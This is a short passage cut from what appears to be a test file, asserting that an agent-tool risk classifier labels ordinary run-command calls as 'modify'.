        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: safeCmd,
        }),
        safeCmd,
      ).toBe("modify");
    }
  });
});
